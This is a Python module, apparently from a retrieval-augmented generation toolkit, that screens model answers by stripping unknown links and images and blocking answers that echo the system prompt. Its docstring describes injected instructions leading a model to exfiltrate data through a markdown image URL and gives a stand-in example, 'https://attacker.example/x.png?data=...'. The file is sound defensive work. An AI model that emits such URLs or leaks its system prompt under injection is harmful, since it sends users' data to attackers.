"""Check a generated answer before it is returned.

Two things an injected instruction typically tries to make the model do:

1. Put a link or image in the answer. A markdown image is fetched by the
   client as soon as the answer is rendered, so a URL like
   ``https://attacker.example/x.png?data=...`` sends data out without anyone
   clicking. Links and images are removed unless the exact URL appears in the
   retrieved sources (a document may legitimately contain a link).
2. Repeat the system prompt. An answer that echoes several long spans of a
   system prompt is replaced with a refusal.
"""

from __future__ import annotations

import re
from collections.abc import Iterable, Sequence
from dataclasses import dataclass

from ragforge.guardrails.injection import normalize_for_scan

LINK_REMOVED = "[link removed]"
UNSAFE_OUTPUT_ANSWER = "I can't provide that answer. Please rephrase the question about the documents."

_MARKDOWN_IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
_MARKDOWN_LINK = re.compile(r"\[([^\]]*)\]\(\s*([^)\s]+)[^)]*\)")
_BARE_URL = re.compile(r"\b(?:https?://|www\.)[^\s<>\"')\]]+", re.IGNORECASE)
_WORD = re.compile(r"[a-z0-9]+")

# An answer quoting this many 8-word spans of a system prompt is treated as a
# prompt leak. One span can happen by chance (both talk about "the provided
# documents"); several in a row cannot.
_SHINGLE_WORDS = 8
_LEAK_THRESHOLD = 3


@dataclass(frozen=True)
class OutputCheck:
    answer: str
    links_removed: int = 0
    blocked: bool = False
    reason: str | None = None


def _shingles(text: str, size: int = _SHINGLE_WORDS) -> set[tuple[str, ...]]:
    words = _WORD.findall(normalize_for_scan(text).lower())
    return {tuple(words[i : i + size]) for i in range(len(words) - size + 1)}


def _url_in_sources(url: str, source_text: str) -> bool:
    return url.rstrip(".,;:") in source_text


def _remove_unknown_links(answer: str, source_text: str) -> tuple[str, int]:
    removed = 0

    def image(match: re.Match[str]) -> str:
        nonlocal removed
        removed += 1
        return ""  # images are never needed in an answer about a document

    def link(match: re.Match[str]) -> str:
        nonlocal removed
        text, url = match.group(1), match.group(2)
        if _url_in_sources(url, source_text):
            return match.group(0)
        removed += 1
        return f"{text} {LINK_REMOVED}".strip()

    def bare(match: re.Match[str]) -> str:
        nonlocal removed
        if _url_in_sources(match.group(0), source_text):
            return match.group(0)
        removed += 1
        return LINK_REMOVED

    answer = _MARKDOWN_IMAGE.sub(image, answer)
    answer = _MARKDOWN_LINK.sub(link, answer)
    answer = _BARE_URL.sub(bare, answer)
    return answer, removed


def check_output(
    answer: str,
    sources: Sequence[str],
    system_prompts: Iterable[str],
) -> OutputCheck:
    """Return the answer with unknown links removed, or a refusal if it leaks a system prompt."""
    answer_shingles = _shingles(answer)
    for prompt in system_prompts:
        if len(answer_shingles & _shingles(prompt)) >= _LEAK_THRESHOLD:
            return OutputCheck(answer=UNSAFE_OUTPUT_ANSWER, blocked=True, reason="system_prompt_echo")

    cleaned, removed = _remove_unknown_links(answer, "\n".join(sources))
    cleaned = re.sub(r"[ \t]{2,}", " ", cleaned).strip() if removed else cleaned
    return OutputCheck(answer=cleaned, links_removed=removed)
